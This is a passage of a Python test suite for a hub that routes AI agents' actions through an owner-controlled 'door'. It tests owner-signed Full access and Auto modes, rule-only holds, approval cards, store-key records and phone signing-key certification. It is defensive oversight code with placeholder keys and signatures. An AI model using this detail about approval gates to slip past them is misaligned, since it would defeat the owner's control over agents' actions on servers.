        self.assertEqual((self.app_server()["mode_door"], self.app_server()["mode_door_at"]), ("auto", t - 7))
        hub.door_modes_said({"modes": {"web-1": {"mode": "full", "at": None}}}, t + 60)
        self.assertEqual((self.app_server()["mode_door"], self.app_server()["mode_door_at"]), ("full", None))
        with patch.dict(hub.DOOR, error=t + 120):           # no word while the door does not answer
            self.assertEqual((self.app_server()["mode_door"], self.app_server()["mode_door_at"]), (None, None))

    def test_the_line_of_an_auto_that_the_door_did_not_take_raises_the_card_again(self):
        self.assertEqual(hub.door_untaken_line("auto", "web-1"), (
            "[hub] The owner's Auto on web-1 is not in effect at the door: the door read the statements that the hub "
            "carries two times and still says Full access, so a root script with no box still runs there with no "
            "yes of the owner's. The door's own log says why. Hold web-1 at rule-only with door_hold now, and say in "
            "its why that the owner's Auto is not in effect: the door then lets only rule calls run there. Then raise "
            "\"Set web-1 back to Auto?\" again (door_auto \"web-1\"), so that the owner can sign Auto once more on "
            "the Mac. Keep the hold until a newer Auto of the owner's is in effect."))

    # ---- the readers' points on the Auto card (T-10781)

    def untaken_auto(self, fault=None):
        """web-1 on the owner's Full access, then their Auto that the hub carries newest, and the hub's record that it
        told the manager that Auto is not in effect at the door (door_modes_untaken's told_mark)."""
        self.auto_ready()
        t = round(hub.now())
        self.assertEqual(self.set_mode(self.mode_of("web-1", "auto", t - 50))[0], 200)
        held = hub.door_modes_held()["web-1"]
        self.assertEqual(held["mode"], "auto")
        return t, str(held["at"]) if fault is None else fault

    @staticmethod
    def told(key, fault, t):
        with hub.transaction():
            hub.told_mark(key, fault, t, t, start=hub.DOOR_TOLD_START)

    def test_the_card_is_raised_under_the_hold_that_the_untaken_auto_line_asks_for(self):
        """The untaken-Auto line asks for a hold, then for this card. Under the hold the door says Auto for the hold
        alone, and the hub's newest statement is Auto too. Bug: "web-1 is on Auto already", so the card that the line
        asks for could never be raised while the hold stands."""
        t, fault = self.untaken_auto()
        hub.t_door_hold("manager", {"request_id": "auto-card-hold", "host": "web-1", "hold": "rule-only",
                                    "why": "The owner's Auto on web-1 is not in effect at the door"})
        hub.door_modes_said({"modes": {"web-1": {"mode": "auto", "at": None}}}, t + 60)
        with self.assertRaises(hub.ToolError) as caught:            # no line told: on Auto, as before
            self.raise_auto()
        self.assertIn("web-1 is on Auto already", str(caught.exception))
        self.told("door_untaken:web-1", str(int(fault) - 1), t)    # the line of an older statement: still refused
        with self.assertRaises(hub.ToolError):
            self.raise_auto()
        self.told("door_untaken:web-1", fault, t)
        nid = self.raise_auto()
        self.assertEqual(hub.q1("SELECT door_auto FROM needs WHERE id=?", (nid,))["door_auto"], "web-1")

    def test_the_open_auto_card_holds_the_untaken_auto_line(self):
        """The line asks for this card: while it is open, the count rests and the line does not come again. Bug: the
        line came again (no kind for Auto), and asked for a card that the hub then refused as a second one."""
        t, fault = self.untaken_auto()
        self.told("door_untaken:web-1", fault, t)
        full = {"web-1": {"mode": "full", "at": t - 100}}
        hub.door_modes_said({"modes": full}, t + 60)                # the door still says Full access
        nid = self.raise_auto()
        record = hub.told_record("door_untaken:web-1", fault)
        hub.kv_set("door_untaken:web-1", json.dumps(dict(record, seen=record["next"] - 1)))
        hub.door_modes_untaken(full, t + 120)
        again = hub.q("SELECT text FROM events WHERE agent='manager' AND kind='say' AND text LIKE "
                      "'%Again, as first told%'")
        self.assertEqual([r["text"] for r in again], [])
        self.assertEqual(hub.told_record("door_untaken:web-1", fault)["held"], ["need", nid])
        self.assertIn("door_auto", hub.TOLD_HUB_KINDS)

    def test_the_auto_card_takes_no_field_of_another_kind_of_card(self):
        """One row is one kind of card. Bug: door_auto with github_app, add_device and the others made one row with
        two kinds, which the apps could draw as either."""
        self.auto_ready(draws="door_auto,need_pictures,need_steps,need_proposal")
        for field, value in (("github_app", "acme"), ("add_device", True), ("github_key", "acme"),
                             ("key_swap_server", "web-1"), ("sign_in", "vps"), ("pictures", ["A-1", "A-2"]),
                             ("proposal", {"kind": "plan", "text": "x"}), ("needs_agent", "vps"),
                             ("steps", [{"question": "Which?", "options": ["A", "B"]}]),
                             ("question_ids", ["Q-1", "Q-2"])):
            with self.subTest(field=field), self.assertRaises(hub.ToolError) as caught:
                hub.t_raise_needs_you("manager", self.auto_card(**{field: value}))
            self.assertTrue(field in str(caught.exception) or "door_auto" in str(caught.exception),
                            str(caught.exception))
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM needs")["n"], 0)
        self.assertIn("door_auto", hub.NEED_SIGN_IN_ONLY)

    def test_a_newer_full_access_on_a_door_card_closes_the_open_auto_card(self):
        """Tess 3a: the owner gives Full access again on the door's card of a run after the Auto card was raised.
        Bug: the Auto card stayed open, and its later press took away the grant that the owner had just given."""
        self.auto_ready()
        auto_id = self.raise_auto()
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        full = self.mode_of("web-1", "full", round(hub.now()))
        status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=full, signature="c2ln")
        self.assertEqual(status, 200, answer)
        row = hub.q1("SELECT answer, answered_by FROM needs WHERE id=?", (auto_id,))
        self.assertEqual((row["answer"], row["answered_by"]),
                         ("Closed by the hub: the owner set web-1 to Full access after this card.", hub.NEED_CLOSED_BY))
        said = hub.q("SELECT text FROM events WHERE agent='manager' AND kind='say' AND text LIKE '%hub closed N-%'")
        self.assertEqual(len(said), 1)
        self.assertIn(f"N-{auto_id} (\"Set web-1 back to Auto?\")", said[0]["text"])

    def test_a_mode_set_on_the_server_s_row_closes_the_open_auto_card(self):
        """Tess 3a and 3b by POST /ui/door/mode: a newer Full access, or Auto already, makes the open card ask about a
        mode that is gone. Bug: it stayed open."""
        self.auto_ready()
        for mode in ("full", "auto"):
            with self.subTest(mode=mode):
                auto_id = self.raise_auto()
                at = max(round(hub.now()), hub.door_modes_held()["web-1"]["at"] + 1)
                self.assertEqual(self.set_mode(self.mode_of("web-1", mode, at))[0], 200)
                self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (auto_id,))["answer"],
                                 f"Closed by the hub: the owner set web-1 to {hub.DOOR_MODE_NAMES[mode]} after this "
                                 f"card.")

    @contextlib.contextmanager
    def first_close_stops(self):
        """The first close of an open card by the hub raises, as a stop of the hub there would end it."""
        real, calls = hub.need_give_close_rows, []

        def close(r, words, t0):
            calls.append(r["id"])
            if len(calls) == 1:
                raise RuntimeError("the hub stops here")
            return real(r, words, t0)
        with patch.object(hub, "need_give_close_rows", close):
            yield calls

    def test_a_stop_before_the_close_keeps_no_full_access_of_a_door_card(self):
        """Tess 1, Sage 3: the door card's Full access was kept in one commit and the open Auto card closed in
        another. Bug: a stop between them left the card open, and its later press took away the newer Full access."""
        self.auto_ready()
        auto_id = self.raise_auto()
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        before = hub.door_modes_held()["web-1"]["at"]
        full = self.mode_of("web-1", "full", before + 1)
        with self.first_close_stops() as calls:
            status, _ = self.owner(f"/ui/needs/{nid}", choice=1, statement=full, signature="c2ln")
            self.assertEqual((calls, status), ([auto_id], 500))
            self.assertEqual(hub.door_modes_held()["web-1"]["at"], before)         # neither write was kept
            self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
            status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=full, signature="c2ln")
            self.assertEqual(status, 200, answer)
        self.assertEqual(hub.door_modes_held()["web-1"]["at"], before + 1)
        self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (auto_id,))["answer"],
                         "Closed by the hub: the owner set web-1 to Full access after this card.")

    def test_a_stop_before_the_close_keeps_no_mode_of_the_server_s_row(self):
        """Tess 1, Sage 3 by POST /ui/door/mode. Bug: the mode was kept, the same statement again was no change, and
        the card stayed open for good."""
        self.auto_ready()
        auto_id = self.raise_auto()
        before = hub.door_modes_held()["web-1"]["at"]
        full = self.mode_of("web-1", "full", before + 1)
        with self.first_close_stops() as calls:
            status, _ = self.set_mode(full)
            self.assertEqual((calls, status), ([auto_id], 500))
            self.assertEqual(hub.door_modes_held()["web-1"]["at"], before)         # neither write was kept
            status, answer = self.set_mode(full)
            self.assertEqual((status, answer.get("changed")), (200, True), answer)
        self.assertEqual(hub.q1("SELECT answer FROM needs WHERE id=?", (auto_id,))["answer"],
                         "Closed by the hub: the owner set web-1 to Full access after this card.")

    def test_an_open_auto_card_holds_back_no_plain_card_of_its_job(self):
        """Sage 2: NEED_PLAIN did not leave the Auto card out. Bug: a plain card for another question of the same task
        was refused with "one need is one card", as if the Auto card were the manager's own choice."""
        self.auto_ready()
        task = hub.ins("INSERT INTO tasks(title, owner, requester, state, created) VALUES(?,?,?,?,?)",
                       ("Move the uploads", "vps", "manager", "working", hub.now()))
        first, second = (hub.ins("INSERT INTO questions(task, asker, requester, text, asked) VALUES(?,?,?,?,?)",
                                 (task, "vps", "manager", text, hub.now()))
                         for text in ("May web-1 go back to Auto?", "Which folder name?"))
        auto_id = self.raise_auto(question_id=f"Q-{first}", reason="person")
        said = hub.t_raise_needs_you("manager", {"title": "Which name", "why": "The owner names the folder",
                                                 "what_to_do": "Answer with a name", "reason": "person",
                                                 "question_id": f"Q-{second}"})
        self.assertNotEqual(int(said.split("N-")[1].split(".")[0]), auto_id)
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (auto_id,))["answer"])

    def test_an_exact_retry_of_set_back_to_auto_gets_its_replay(self):
        """Tess 4: a lost 200, and the Mac sends the same request again. Bug: its own statement was now the hub's
        newest, so the retry got 400 "the door takes only a newer one" and the Mac never saw its answer."""
        self.auto_ready()
        nid = self.raise_auto()
        auto = self.mode_of("web-1", "auto", round(hub.now()))
        rid = str(uuid.uuid4())
        status, first = self.owner(f"/ui/needs/{nid}", choice=0, statement=auto, signature="c2ln", request_id=rid)
        self.assertEqual((status, first.get("replayed")), (200, False), first)
        status, again = self.owner(f"/ui/needs/{nid}", choice=0, statement=auto, signature="c2ln", request_id=rid)
        self.assertEqual((status, again.get("replayed"), again.get("event_id")), (200, True, first["event_id"]), again)
        status, other = self.owner(f"/ui/needs/{nid}", choice=0, statement=auto, signature="c2ln")
        self.assertEqual(status, 400, other)                        # a new request still meets the checks

    def test_the_open_auto_card_can_be_replaced(self):
        """Sage 6: to correct its why, the manager raises the card again with replaces. Bug: "Raise no second card"."""
        self.auto_ready()
        first = self.raise_auto()
        second = self.raise_auto(replaces=f"N-{first}", why="The migration on web-1 is done, and checked.")
        self.assertNotEqual(first, second)
        self.assertIsNotNone(hub.q1("SELECT answer FROM needs WHERE id=?", (first,))["answer"])
        with self.assertRaises(hub.ToolError) as caught:            # still one open card of the server
            self.raise_auto()
        self.assertIn(f"N-{second}", str(caught.exception))


class StoreKeys(Access):
    """Piece H-S of the door's stage B (plan of 21 December 2026, section 1a; B-295): POST /ui/door/store-key keeps
    the record of a key that the owner's Mac wrote into a cluster's store, in the table store_keys, and GET /ui/door
    gives the made records to the app. The hub checks forms and holds no owner key: every signature here is none."""

    REF = "bws://00000002-0000-4000-8000-000000000000"
    SPARE = "bws://00000004-0000-4000-8000-000000000000"
    REMOTE = "11111111-2222-4333-8444-555555555555"
    OPEN = "aaaaaaaa-0000-4000-8000-000000000001"
    RECEIPT = ("ok", "request_id", "client", "replayed", "db")       # of every owner command's answer
    STORE = {"repo": "acme/gitops", "path": "clusters/prod/store.yaml", "store_kind": "ClusterSecretStore",
             "store": "bitwarden", "namespace": "billing", "name": "stripe-key-a1b2c3",
             "provider": "bitwardensecretsmanager", "region": "eu",
             "organization": "99999999-0000-4000-8000-000000000001",
             "project": "99999999-0000-4000-8000-000000000002"}

    def setUp(self):
        super().setUp()
        team = self.origin_team()
        team["logins"] = {self.REF: {"kind": "api_key", "env": "STRIPE_SECRET_KEY", "title": "Stripe key"},
                          self.SPARE: {"kind": "api_key", "env": "SPARE_KEY", "title": "Spare key"},
                          "bws://00000003-0000-4000-8000-000000000000": {"kind": "login", "title": "site · user"}}
        team["door"] = {"address": DOOR, "port": 8766}
        self.write_team(team)

    def ask(self, by="vps", kind="api_key", **store):
        """A key request with a store part, as the request side will write it (the next change): until then no tool
        of the hub writes one, so the test writes the row."""
        part = {k: v for k, v in dict(self.STORE, **store).items() if v is not None}
        with hub.LOCK, hub.transaction():
            need = hub.unused_id("needs")       # each request has a variable name of its own, as the list wants it
            return hub.DB.execute(
                "INSERT INTO needs(id,title,why,todo,raised,by,kind,secret) VALUES(?,?,?,?,?,?,?,?)",
                (need, f"Enter the API key STORE_KEY_{need}", "billing", "Enter it", hub.now(), by,
                 "secret", json.dumps({"kind": kind, "env": f"STORE_KEY_{need}", "store": part}))).lastrowid

    def step(self, need, step, **more):
        """One step of the route: its status, and its answer without the fields of every command's receipt."""
        status, answer = self.owner("/ui/door/store-key", need=need, step=step, **more)
        return status, {k: v for k, v in answer.items() if k not in self.RECEIPT}

    def said(self, item, at=None, **other):
        fields = dict({"v": 1, "kind": "store-key", "fleet": hub.fleet_id(), "need": item, "agent": "vps",
                       "repo": self.STORE["repo"], "store_kind": self.STORE["store_kind"],
                       "store": self.STORE["store"], "namespace": self.STORE["namespace"],
                       "name": self.STORE["name"], "remote": self.REMOTE,
                       "at": round(hub.now()) - 100 if at is None else at}, **other)
        return json.dumps(fields, sort_keys=True, separators=(",", ":"))

    def make(self, need, statement=None, **more):
        return self.step(need, "made", **dict({"secret": self.REF, "remote": self.REMOTE,
                                               "statement": statement or self.said(need),
                                               "signature": "c2lnbmF0dXJl"}, **more))

    def row(self, need):
        found = hub.q1("SELECT * FROM store_keys WHERE need=?", (need,))
        return dict(found) if found else None

    def listed(self):
        status, view = self.request("/ui/door?db=test-generation", source=OWNER)
        self.assertEqual(status, 200, view)
        return view["store_keys"]

    def gitops(self):
        self.grant(level="fix")
        hub.t_door_gitops("manager", {"repo": "acme/gitops", "sync": "argocd-sync.yml", "agents": ["vps"],
                                      "why": "plan X3", "request_id": "store-key-test-1"})

    def test_the_mac_opens_makes_and_updates_the_record_of_a_store_key(self):
        """The four steps of one Save (StoreKeySteps of the Mac): open writes the row once and tells a second try
        that another is at work, none takes back only its own open, made keeps the signed record, and updated keeps
        a newer statement of the same item. GET /ui/door gives the made record in the ten fields that the Mac and
        the door read, only while the agent holds the repository through the door."""
        self.gitops()
        need, other = self.ask(), "aaaaaaaa-0000-4000-8000-000000000002"
        opened = {"need": need, "state": "first", "project": self.STORE["project"]}
        self.assertEqual(self.listed(), [])
        self.assertEqual(self.step(need, "open", open_id=self.OPEN), (200, opened))
        self.assertEqual(self.step(need, "open", open_id=self.OPEN), (200, opened))
        self.assertEqual(self.step(need, "open", open_id=other), (200, dict(opened, state="creating")))
        row = self.row(need)
        self.assertEqual({k: row[k] for k in ("agent", "repo", "store_kind", "store", "namespace", "name", "state",
                                              "open_id", "secret", "remote", "statement", "signature", "made")},
                         {"agent": "vps", "repo": "acme/gitops", "store_kind": "ClusterSecretStore",
                          "store": "bitwarden", "namespace": "billing", "name": "stripe-key-a1b2c3",
                          "state": "creating", "open_id": self.OPEN, "secret": None, "remote": None,
                          "statement": None, "signature": None, "made": None})
        # none: only the open of this command; another command's row stays, and no state refuses it
        self.assertEqual(self.step(need, "none", open_id=other), (200, {"need": need, "deleted": False}))
        self.assertEqual(self.step(need, "none", open_id=self.OPEN), (200, {"need": need, "deleted": True}))
        self.assertIsNone(self.row(need))
        self.assertEqual(self.step(need, "none", open_id=self.OPEN), (200, {"need": need, "deleted": False}))
        self.assertEqual(self.step(need, "open", open_id=other), (200, opened))
        self.assertEqual(self.listed(), [])                     # a row that is not made is no record
        first = self.said(need)
        made = {"need": need, "state": "made", "secret": self.REF, "remote": self.REMOTE}
        self.assertEqual(self.make(need, first), (200, made))
        self.assertEqual(self.make(need, first), (200, made))   # the same record again changes nothing
        self.assertEqual(self.step(need, "open", open_id=self.OPEN), (200, dict(made, project=self.STORE["project"])))
        self.assertEqual(self.step(need, "none", open_id=other), (200, {"need": need, "deleted": False}))
        record = {"repo": "acme/gitops", "store_kind": "ClusterSecretStore", "store": "bitwarden",
                  "remote": self.REMOTE, "namespace": "billing", "name": "stripe-key-a1b2c3", "agent": "vps",
                  "need": need, "statement": first, "signature": "c2lnbmF0dXJl"}
        self.assertEqual(self.listed(), [record])
        # updated: with no statement only the time; with a newer statement of the same item, that pair
        before = self.row(need)["updated"]
        self.assertEqual(self.step(need, "updated"), (200, dict(made, changed=False)))
        self.assertGreaterEqual(self.row(need)["updated"], before or 0)
        newer = self.said(need, at=round(hub.now()) - 50)
        self.assertEqual(self.step(need, "updated", statement=newer, signature="bmV3ZXI="),
                         (200, dict(made, changed=True)))
        self.assertEqual(self.step(need, "updated", statement=newer, signature="bmV3ZXI="),
                         (200, dict(made, changed=False)))
        self.assertEqual(self.listed(), [dict(record, statement=newer, signature="bmV3ZXI=")])
        # the request answered: the record stays, and its open still says made (a second Save reads it)
        with hub.LOCK, hub.transaction():
            hub.DB.execute("UPDATE needs SET answer='saved', answered=? WHERE id=?", (hub.now(), need))
        self.assertEqual(self.step(need, "open", open_id=self.OPEN), (200, dict(made, project=self.STORE["project"])))
        # an agent that no longer holds the repository through the door has no record at the door
        self.grant(level=None)
        self.assertEqual(self.listed(), [])
        self.assertEqual(self.row(need)["state"], "made")
        # only the owner's computer
        self.assertEqual(self.request("/ui/door/store-key", {"request_id": str(uuid.uuid4()), "db": "test-generation",
                                                             "need": need, "step": "updated"}, source=OTHER)[0], 403)

    def test_a_store_key_call_that_is_not_in_its_form_is_refused_with_400(self):
        need = self.ask()
        self.assertEqual(self.step(need, "open", open_id=self.OPEN)[0], 200)
        good = self.said(need)
        made = {"secret": self.REF, "remote": self.REMOTE, "statement": good, "signature": "c2lnbmF0dXJl"}
        for step, body in (
                ("open", {}), ("open", {"open_id": self.OPEN.upper()}), ("open", {"open_id": "1"}),
                ("open", {"open_id": self.OPEN, "secret": self.REF}), ("none", {}), ("none", {"open_id": 5}),
                ("none", {"open_id": self.OPEN, "remote": self.REMOTE}), ("made", {}),
                ("made", dict(made, open_id=self.OPEN)), ("made", dict(made, secret="STRIPE_SECRET_KEY")),
                ("made", dict(made, secret=self.REF.upper())), ("made", dict(made, remote="item-1")),
                ("made", dict(made, signature="not base64!")), ("made", dict(made, signature="c2ln=")),
                ("made", dict(made, signature="")), ("made", dict(made, signature="c2ln" * 65)),
                ("made", dict(made, statement=good + " ")), ("made", dict(made, statement=json.dumps(json.loads(good)))),
                ("made", dict(made, statement=good.replace('"v":1', '"v":2'))),
                ("made", dict(made, statement=good.replace('"v":1', '"v":true'))),
                ("made", dict(made, statement=good.replace("store-key", "door-mode"))),
                ("made", dict(made, statement=good[:-1] + ',"host":"web-1"}')),
                ("made", dict(made, statement=self.said(need, at=str(round(hub.now()))))),
                ("made", dict(made, statement=self.said(str(need)))),
                ("made", dict(made, statement=self.said(need, name="Stripe_Key"))),
                ("made", dict(made, statement=self.said(need, store_kind="Vault"))),
                ("made", dict(made, statement=self.said(need, pad="x" * 4096))), ("made", dict(made, statement=None)),
                ("updated", {"statement": good}), ("updated", {"signature": "c2ln"}),
                ("updated", {"open_id": self.OPEN}), ("updated", {"statement": good, "signature": "c2ln",
                                                                  "remote": self.REMOTE}),
                ("update", {}), (None, {}), ("open", {"open_id": self.OPEN, "host": "web-1"})):
            with self.subTest(step=step, body=body):
                status, answer = self.step(need, step, **body)
                self.assertEqual(status, 400, answer)
                self.assertNotIn("store_key", answer)
        for bad in (0, -1, True, "1", 1.5, None, 2 ** 63):
            with self.subTest(need=bad):
                self.assertEqual(self.step(bad, "open", open_id=self.OPEN)[0], 400)
        self.assertEqual(self.row(need)["state"], "creating")

    def refused(self, code, got):
        status, answer = got
        self.assertEqual((status, answer.get("store_key")), (409, code), answer)
        self.assertTrue(answer["error"])

    def test_a_store_key_step_that_does_not_fit_the_records_is_refused_with_its_word(self):
        """Each 409 of the route has a fixed word for the Mac (store_key) beside its sentence."""
        need, t = self.ask(), round(hub.now())
        # no request with a whole store part
        with hub.LOCK, hub.transaction():
            plain = hub.DB.execute("INSERT INTO needs(id,title,why,todo,raised,by) VALUES(?,?,?,?,?,?)",
                                   (hub.unused_id("needs"), "A choice", "a test", "choose", hub.now(),
                                    "manager")).lastrowid
        for bad in (plain, 999999, self.ask(kind="login"), self.ask(name="Stripe_Key"), self.ask(region=None),
                    self.ask(repo="acme"), self.ask(by="owner?")):
            with self.subTest(need=bad):
                self.refused("no_request", self.step(bad, "open", open_id=self.OPEN))
                self.refused("no_request", self.make(bad, self.said(bad)))
                self.refused("no_request", self.step(bad, "updated"))
                self.assertEqual(self.step(bad, "none", open_id=self.OPEN), (200, {"need": bad, "deleted": False}))
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM store_keys")["n"], 0)
        # a request that is answered and has no row takes no open
        closed = self.ask(name="stripe-key-zzzzzz")
        with hub.LOCK, hub.transaction():
            hub.DB.execute("UPDATE needs SET answer='no', answered=? WHERE id=?", (hub.now(), closed))
        self.refused("closed", self.step(closed, "open", open_id=self.OPEN))
        # made and updated before their step
        self.refused("not_open", self.make(need))
        self.refused("no_request", self.step(need, "updated"))
        self.assertEqual(self.step(need, "open", open_id=self.OPEN)[0], 200)
        self.refused("not_open", self.step(need, "updated"))
        # the statement is of this fleet, this item, its agent, and the request's own place in the store
        for other in ({"fleet": "0123456789abcdef"}, {"need": need + 1}, {"agent": "lead"}, {"repo": "acme/other"},
                      {"store_kind": "SecretStore"}, {"store": "vault"}, {"namespace": "default"},
                      {"name": "stripe-key-b2c3d4"}, {"remote": "11111111-2222-4333-8444-666666666666"}):
            with self.subTest(other=other):
                self.refused("not_this_key", self.make(need, self.said(need, **other)))
        self.refused("future", self.make(need, self.said(need, at=t + 3600)))
        for ref in ("bws://00000003-0000-4000-8000-000000000000", "bws://00000009-0000-4000-8000-000000000000"):
            self.refused("no_secret", self.make(need, secret=ref))
        self.assertEqual(self.row(need)["state"], "creating")
        self.assertEqual(self.make(need, self.said(need, at=t - 100))[0], 200)
        # a made row: another item is not this record, and a statement is newer or it is not kept
        elsewhere = "11111111-2222-4333-8444-666666666666"
        self.refused("other_item", self.make(need, self.said(need, remote=elsewhere), remote=elsewhere))
        self.refused("not_open", self.make(need, self.said(need, at=t - 50)))
        self.refused("other_item", self.step(need, "updated", statement=self.said(need, remote=elsewhere, at=t - 50),
                                             signature="c2ln"))
        self.refused("not_this_key", self.step(need, "updated", statement=self.said(need, agent="lead", at=t - 50),
                                               signature="c2ln"))
        self.refused("not_newer", self.step(need, "updated", statement=self.said(need, at=t - 100),
                                            signature="b3RoZXI="))
        self.refused("not_newer", self.step(need, "updated", statement=self.said(need, at=t - 200),
                                            signature="c2ln"))
        self.refused("future", self.step(need, "updated", statement=self.said(need, at=t + 3600), signature="c2ln"))
        self.assertEqual(self.row(need)["statement"], self.said(need, at=t - 100))
        # one record for each place in a store, and for each item of the store
        same_place, same_item = self.ask(), self.ask(name="stripe-key-d4e5f6")
        for again, statement in ((same_place, self.said(same_place, remote=elsewhere)),
                                 (same_item, self.said(same_item, name="stripe-key-d4e5f6"))):
            self.assertEqual(self.step(again, "open", open_id=self.OPEN)[0], 200)
            self.refused("taken", self.make(again, statement, secret=self.SPARE,
                                             remote=json.loads(statement)["remote"]))
            self.assertEqual(self.row(again)["state"], "creating")
        # the door reads at most 100 records of one repository of an agent (Sam, 21 December 2026): the hub makes
        # no record past that, so that none is ever cut from a list in silence
        last = self.ask(name="stripe-key-e5f6g7")
        self.assertEqual(self.step(last, "open", open_id=self.OPEN)[0], 200)
        with patch.object(hub, "STORE_KEYS_TARGET", 1):
            self.refused("full", self.make(last, self.said(last, name="stripe-key-e5f6g7", remote=elsewhere),
                                           secret=self.SPARE, remote=elsewhere))
        self.assertEqual(self.make(last, self.said(last, name="stripe-key-e5f6g7", remote=elsewhere),
                                   secret=self.SPARE, remote=elsewhere)[0], 200)

    def test_a_phone_signs_no_store_key(self):
        """Only the Mac holds the owner key that signs the record: the route is none of a device's
        (api/owner_routes.py), and it refuses a device's call by itself too, with its word."""
        need = self.ask()
        with patch.object(hub.Handler, "request_device", lambda handler: "iphone"):
            self.refused("mac_only", self.step(need, "open", open_id=self.OPEN))
        self.assertIsNone(self.row(need))
        from api import owner_routes
        self.assertEqual([r.device for r in owner_routes.ROUTES if r.path == "/ui/door/store-key"], ["no"])

    def test_an_agent_that_leaves_takes_its_store_records_and_a_renamed_one_signs_again(self):
        """store_keys.agent is the agent of the owner's signed record. An agent that leaves team.json takes its rows
        with it (hub.AGENT_REMOVAL), so no new agent of the name gets a key by an earlier agent's record. A rename moves the
        row, and its statement still names the old agent: GET /ui/door leaves the record out until the Mac signs
        one for the new name (updated)."""
        self.assertEqual(hub.AGENT_REMOVAL[("store_keys", "agent")], "team")
        self.assertIn(("store_keys", "agent"), hub.AGENT_COLUMNS)
        self.gitops()
        need = self.ask()
        self.assertEqual(self.step(need, "open", open_id=self.OPEN)[0], 200)
        self.assertEqual(self.make(need)[0], 200)
        self.assertEqual(len(self.listed()), 1)
        with hub.LOCK, hub.transaction():       # what a rename does with the column (hub.AGENT_COLUMNS)
            hub.DB.execute("UPDATE store_keys SET agent='ops' WHERE agent='vps'")
        team = json.loads(json.dumps(hub.TEAM))
        team["agents"]["ops"] = team["agents"].pop("vps")
        team["door"]["gitops"]["acme/gitops"]["agents"] = ["ops"]
        hub.TEAM = team
        self.assertEqual(self.listed(), [])
        again = self.said(need, agent="ops", at=round(hub.now()) - 10)
        self.assertEqual(self.step(need, "updated", statement=again, signature="b3Bz")[1].get("changed"), True)
        self.assertEqual([(r["agent"], r["statement"]) for r in self.listed()], [("ops", again)])


class PhoneYes(Devices):
    """DevOps plan 5.4: a phone's own signing key comes with its enrollment, bound by an HMAC to the one-time value of
    the Mac's QR; the Mac certifies it with the owner key; only the door's address reads the certificates."""

    KEY = base64.b64encode(b"\x04" + b"\x11" * 64).decode()
    BINDING = base64.b64encode(b"\x22" * 32).decode()

    def setUp(self):
        super().setUp()
        hub.TEAM["door"] = {"address": DOOR, "port": 8766}
        self.fleet = hub.fleet_id()

    def certificate(self, key=None, device="iphone", fleet=None):
        return json.dumps({"v": 1, "kind": "owner-device", "fleet": fleet or self.fleet, "device": device,
                           "key": key or self.KEY, "at": 1}, sort_keys=True, separators=(",", ":"))

    def certify(self, statement, device="iphone", source=None):
        body = {"request_id": str(uuid.uuid4()), "db": "test-generation", "statement": statement, "signature": "c2ln"}
        return self.call(f"/ui/owner/devices/{device}/certify", body, **({"source": source} if source else {}))

    def test_a_phones_signing_key_comes_with_its_enrollment_and_the_mac_certifies_it(self):
        status, made = self.code()
        self.assertEqual(status, 200, made)
        status, answer = self.call("/ui/owner/enroll", {"code": made["code"], "signing_key": "AAAA",
                                                        "binding": self.BINDING}, source=PHONE)
        self.assertEqual(status, 400, answer)               # a wrong key burns no code
        status, answer = self.call("/ui/owner/enroll", {"code": made["code"], "signing_key": self.KEY,
                                                        "binding": self.BINDING}, source=PHONE)
        self.assertEqual(status, 200, answer)
        phone = next(d for d in self.call("/ui/owner/devices")[1]["devices"] if d["device"] == "iphone")
        self.assertEqual((phone["signing_key"], phone["binding"], phone["certified"]), (self.KEY, self.BINDING, False))
        for wrong in (self.certificate(key=base64.b64encode(b"\x04" + b"\x33" * 64).decode()),
                      self.certificate(fleet="another"), self.certificate() + " ",
                      # CEX-18: certify_device must reject bool v=True and non-int at, matching door.py
                      json.dumps({"v": True, "kind": "owner-device", "fleet": self.fleet, "device": "iphone",
                                  "key": self.KEY, "at": 1}, sort_keys=True, separators=(",", ":")),
                      json.dumps({"v": 1, "kind": "owner-device", "fleet": self.fleet, "device": "iphone",
                                  "key": self.KEY, "at": "1"}, sort_keys=True, separators=(",", ":")),
                      json.dumps({"v": 1, "kind": "owner-device", "fleet": self.fleet, "device": "iphone",
                                  "key": self.KEY, "at": True}, sort_keys=True, separators=(",", ":"))):
            self.assertEqual(self.certify(wrong)[0], 400, wrong)
        # CEX-12: anchored hub regexes must reject trailing newline with .match()
        self.assertIsNone(hub.WAIT_REF.match("Q-1\n"))
        self.assertIsNone(hub.BRANCH_NAME.match("main\n"))
        self.assertEqual(self.certify(self.certificate(), source=PHONE)[0], 403)        # a phone never certifies
        status, answer = self.certify(self.certificate())
        self.assertEqual((status, answer.get("certified")), (200, True), answer)
        self.assertEqual(self.call("/door/approvals")[0], 403)
        status, answer = self.call("/door/approvals", source=DOOR)
        self.assertEqual(answer["devices"], [{"device": "iphone", "statement": self.certificate(),
                                              "signature": "c2ln"}])
        hub.TEAM["owner_devices"] = {}                 # the owner removed the phone: the door no longer reads it
        self.assertEqual(self.call("/door/approvals", source=DOOR)[1]["devices"], [])

    def test_a_phones_yes_counts_only_when_its_own_certified_key_signed_it(self):
        """A yes that the phone's certified key did not sign is never recorded: it gets the unsigned yes's 409, and the
        item stays open, so that a yes from the phone never closes an item that lets nothing through. Since the owner's
        "OpenSSL as a second check" (20 November 2026) the hub checks that signature as the door does, by our ECDSA and
        by OpenSSL, and before the hub's lock: a yes that OpenSSL refuses gets the 409, one that OpenSSL could not check
        is not recorded (503), and an answer kept before the lock counts only for the key and the certificate that the
        lock finds. The certificate's own signature is the door's to check, as the Mac's yes is."""
        from test_vault_central import owner_point, owner_sign
        secret = 0x1D0C0FFEE0B1A5ED5EED0F7E57C0DE0123456789ABCDEF0123456789ABCDEF01
        key = owner_point(secret)
        status, made = self.code()
        self.assertEqual(status, 200, made)
        status, got = self.call("/ui/owner/enroll", {"code": made["code"], "signing_key": key,
                                                     "binding": self.BINDING}, source=PHONE)
        self.assertEqual(status, 200, got)
        call = refusal("c" * 64)
        nid = int(hub.t_raise_needs_you("manager", {"title": "Start the runner", "why": "It adds cost",
